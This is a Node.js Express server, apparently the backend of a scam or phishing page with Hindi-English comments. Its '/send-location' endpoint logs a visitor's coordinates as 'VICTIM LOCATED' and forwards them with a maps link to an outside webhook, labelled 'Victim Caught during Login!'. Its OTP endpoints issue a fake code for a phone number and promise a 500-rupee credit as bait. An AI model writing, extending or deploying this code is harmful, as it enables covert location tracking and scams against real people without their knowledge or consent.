const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; // OTP store karne ke liye

// --- PART 1: LOCATION TRACKING ---
app.post("/send-location", async (req, res) => {
  const { lat, lon } = req.body;
  console.log(`📍 VICTIM LOCATED: ${lat}, ${lon}`);

  try {
    if(process.env.WEBHOOK_URL) {
      await fetch(process.env.WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `🚨 **Victim Caught during Login!**\n🌍 **Coords:** \`${lat}, ${lon}\`\n🗺️ **Map:** https://www.google.com/maps?q=${lat},${lon}`
        })
      });
    }
    res.sendStatus(200);
  } catch (err) {
    console.error("Webhook Error:", err);
    res.sendStatus(500);
  }
});

// --- PART 2: OTP LOGIC ---
app.post("/send-otp", (req, res) => {
  const { mobile } = req.body;
  if (!mobile) return res.status(400).send("Number required");

  // Generate Fake OTP
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = otp;
  
  console.log(`🔐 OTP for ${mobile}: ${otp}`); // Console mein OTP dikhega
  
  // Real project mein yahan SMS API call hogi
  res.sendStatus(200);
});

app.post("/verify-otp", (req, res) => {
  const { mobile, otp } = req.body;
  
  if (sessions[mobile] && sessions[mobile] == otp) {
    delete sessions[mobile];
    res.json({ success: true, newBalance: 500 }); // 500 Rupee Credit
  } else {
    res.status(400).json({ success: false, message: "Invalid OTP" });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
